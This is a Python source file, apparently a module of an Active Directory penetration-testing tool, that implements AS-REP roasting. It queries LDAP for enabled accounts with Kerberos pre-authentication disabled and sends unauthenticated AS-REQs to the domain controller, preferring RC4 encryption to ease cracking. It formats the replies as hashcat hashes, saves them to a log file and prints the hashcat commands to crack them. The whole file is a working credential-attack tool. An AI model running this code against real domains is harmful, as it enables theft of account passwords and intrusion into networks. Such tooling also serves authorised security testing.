# asreproast: enumerate accounts with Kerberos pre-authentication disabled
# (DONT_REQ_PREAUTH) and request AS-REPs to print crackable hashes.
# Hash format follows impacket's GetNPUsers (hashcat 18200 / 32100 / 32200).
import builtins
import os
import random
import re
from binascii import hexlify
from datetime import datetime, timedelta, timezone

from rich import print

UF_DONT_REQUIRE_PREAUTH = 0x00400000
UF_ACCOUNTDISABLE = 0x00000002

ETYPE_RC4_HMAC = 23
ETYPE_AES128_CTS_HMAC_SHA1_96 = 17
ETYPE_AES256_CTS_HMAC_SHA1_96 = 18

HASHCAT_MODES = {
    ETYPE_RC4_HMAC: 18200,
    ETYPE_AES128_CTS_HMAC_SHA1_96: 32100,
    ETYPE_AES256_CTS_HMAC_SHA1_96: 32200,
}
ETYPE_NAMES = {
    ETYPE_RC4_HMAC: "RC4-HMAC",
    ETYPE_AES128_CTS_HMAC_SHA1_96: "AES128-CTS-HMAC-SHA1-96",
    ETYPE_AES256_CTS_HMAC_SHA1_96: "AES256-CTS-HMAC-SHA1-96",
}


def format_asrep_hash(username, realm, etype, cipher):
    """Build a hashcat-compatible $krb5asrep$ hash from AS-REP cipher bytes."""
    realm = str(realm)
    if etype in (ETYPE_AES128_CTS_HMAC_SHA1_96, ETYPE_AES256_CTS_HMAC_SHA1_96):
        checksum = hexlify(cipher[-12:]).decode()
        data = hexlify(cipher[:-12]).decode()
        return f"$krb5asrep${etype}${username}${realm}${checksum}${data}"

    checksum = hexlify(cipher[:16]).decode()
    data = hexlify(cipher[16:]).decode()
    return f"$krb5asrep${etype}${username}@{realm}:{checksum}${data}"


def request_asrep_hash(session, username, realm, dc_ip):
    """Send an unauthenticated AS-REQ for username and return (hash_line, etype).

    Returns None when the KDC requires pre-authentication (not vulnerable).
    """
    from impacket.krb5 import constants
    from impacket.krb5.asn1 import (
        AS_REQ,
        AS_REP,
        KERB_PA_PAC_REQUEST,
        KRB_ERROR,
        seq_set,
        seq_set_iter,
    )
    from impacket.krb5.kerberosv5 import KerberosError, sendReceive
    from impacket.krb5.types import KerberosTime, Principal
    from pyasn1.codec.der import decoder, encoder
    from pyasn1.type.univ import noValue

    realm = str(realm).upper()
    client_name = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    server_name = Principal(f"krbtgt/{realm}", type=constants.PrincipalNameType.NT_PRINCIPAL.value)

    pac_request = KERB_PA_PAC_REQUEST()
    pac_request["include-pac"] = True
    encoded_pac_request = encoder.encode(pac_request)

    as_req = AS_REQ()
    as_req["pvno"] = 5
    as_req["msg-type"] = int(constants.ApplicationTagNumbers.AS_REQ.value)

    as_req["padata"] = noValue
    as_req["padata"][0] = noValue
    as_req["padata"][0]["padata-type"] = int(
        constants.PreAuthenticationDataTypes.PA_PAC_REQUEST.value
    )
    as_req["padata"][0]["padata-value"] = encoded_pac_request

    req_body = seq_set(as_req, "req-body")
    opts = [
        constants.KDCOptions.forwardable.value,
        constants.KDCOptions.renewable.value,
        constants.KDCOptions.proxiable.value,
    ]
    req_body["kdc-options"] = constants.encodeFlags(opts)
    seq_set(req_body, "sname", server_name.components_to_asn1)
    seq_set(req_body, "cname", client_name.components_to_asn1)
    req_body["realm"] = realm

    now = datetime.now(timezone.utc) + timedelta(days=1)
    req_body["till"] = KerberosTime.to_asn1(now)
    req_body["rtime"] = KerberosTime.to_asn1(now)
    req_body["nonce"] = random.getrandbits(31)

    def _send_with_etypes(etypes):
        seq_set_iter(req_body, "etype", etypes)
        message = encoder.encode(as_req)
        return sendReceive(message, realm, dc_ip)

    def _is_error(exc, error_code):
        try:
            return exc.getErrorCode() == error_code
        except Exception:
            return False

    preauth_required = constants.ErrorCodes.KDC_ERR_PREAUTH_REQUIRED.value
    etype_not_supported = constants.ErrorCodes.KDC_ERR_ETYPE_NOSUPP.value

    # Try RC4 first so the resulting AS-REP is hashcat mode 18200 whenever
    # the account supports it, then fall back to AES.
    try:
        raw = _send_with_etypes((ETYPE_RC4_HMAC,))
    except KerberosError as exc:
        if _is_error(exc, etype_not_supported):
            try:
                raw = _send_with_etypes(
                    (ETYPE_AES256_CTS_HMAC_SHA1_96, ETYPE_AES128_CTS_HMAC_SHA1_96)
                )
            except KerberosError as exc2:
                if _is_error(exc2, preauth_required):
                    return None
                raise
        elif _is_error(exc, preauth_required):
            return None
        else:
            raise

    try:
        as_rep = decoder.decode(raw, asn1Spec=AS_REP())[0]
    except Exception:
        # Some impacket versions return the KRB_ERROR payload instead of raising.
        try:
            krb_error = decoder.decode(raw, asn1Spec=KRB_ERROR())[0]
        except Exception as exc:
            raise Exception(f"unexpected KDC reply: {exc}")
        code = int(krb_error["error-code"])
        if code == preauth_required:
            return None
        raise Exception(f"KDC returned error code {code}")

    enc = as_rep["enc-part"]
    etype = int(enc["etype"])
    cipher = enc["cipher"].asOctets()
    hash_line = format_asrep_hash(username, realm, etype, cipher)
    return hash_line, etype


def _sanitize_path_component(value):
    return re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", str(value))


def _save_hashes(session, hashes):
    """Save AS-REP hashes one per line under ./logs; returns the file path."""
    domain = session.get("domain") or "domain"
    log_dir = os.path.join(os.getcwd(), "logs")
    os.makedirs(log_dir, exist_ok=True)
    filename = _sanitize_path_component(
        f"{domain}_asreproast_{datetime.now().strftime('%Y-%m-%d_%H%M%S')}.log"
    )
    path = os.path.join(log_dir, filename)
    with open(path, "w", encoding="utf-8") as outfile:
        for _, line in hashes:
            outfile.write(line + "\n")
    return path


def asreproastable(conn, base_dn, session=None):
    """Enumerate AS-REP roastable accounts and request/print their hashes."""
    search_filter = (
        "(&(objectClass=user)(!(objectClass=computer))"
        f"(!(userAccountControl:1.2.840.113556.1.4.803:={UF_ACCOUNTDISABLE}))"
        f"(userAccountControl:1.2.840.113556.1.4.803:={UF_DONT_REQUIRE_PREAUTH}))"
    )
    conn.search(base_dn, search_filter, attributes=["sAMAccountName"])
    print("\n[bold red]AS-REP Roastable Accounts[/bold red]")

    accounts = []
    for entry in conn.entries:
        user = str(entry.sAMAccountName)
        if not user or user == "None":
            continue
        print(f"[bold red] {user}[/bold red]")
        accounts.append(user)

    if not accounts:
        print("[yellow][!] No AS-REP roastable accounts found.[/yellow]")
        return []

    if session is None:
        print("[yellow][!] No active session available to determine the DC/domain.[/yellow]")
        return []

    domain = session.get("domain")
    dc_ip = session.get("ip")
    if not domain or not dc_ip:
        print("[bold red][-] Session is missing the domain or DC IP.[/bold red]")
        return []
    realm = domain.upper()

    hashes = []
    etypes_seen = set()
    print("\n[bold cyan]Requesting AS-REP hashes...[/bold cyan]")

    for user in accounts:
        try:
            result = request_asrep_hash(session, user, realm, dc_ip)
        except Exception as exc:
            print(f"[bold red][-] {user}: failed to request AS-REP: {exc}[/bold red]")
            continue

        if result is None:
            print(f"[yellow][!] {user}: KDC requires pre-authentication, skipping.[/yellow]")
            continue

        hash_line, etype = result
        etype_name = ETYPE_NAMES.get(etype, f"etype {etype}")
        print(f"[bold green][+] {user} ({etype_name})[/bold green]")
        builtins.print(hash_line)
        hashes.append((user, hash_line))
        etypes_seen.add(etype)

    if not hashes:
        print("[bold yellow][!] No AS-REP hashes obtained.[/bold yellow]")
        return []

    try:
        path = _save_hashes(session, hashes)
    except OSError as exc:
        print(f"[bold red][-] Could not save hashes: {exc}[/bold red]")
    else:
        print(f"[bold green][+] Saved {len(hashes)} AS-REP hash(es) to {path}[/bold green]")
        modes = sorted({HASHCAT_MODES[etype] for etype in etypes_seen if etype in HASHCAT_MODES})
        for mode in modes:
            print(f"[*] Crack with: hashcat -m {mode} \"{path}\" <wordlist>")

    return hashes
